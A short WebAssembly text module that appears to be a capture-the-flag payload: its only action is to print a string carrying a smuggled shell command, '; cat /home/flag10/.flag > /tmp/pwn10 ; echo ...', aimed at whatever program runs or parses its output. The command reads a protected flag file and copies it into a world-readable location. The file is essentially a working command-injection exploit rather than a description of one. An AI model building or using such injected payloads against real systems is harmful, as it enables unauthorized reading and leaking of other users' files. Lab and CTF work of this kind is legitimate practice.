(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 8) "v1:; cat /home/flag10/.flag > /tmp/pwn10 ; echo X53:a492f646\n")
  (func $main (export "_start")
    (i32.store (i32.const 0) (i32.const 8))
    (i32.store (i32.const 4) (i32.const 61))
    (call $fd_write (i32.const 1) (i32.const 0) (i32.const 1) (i32.const 100))
    drop)
)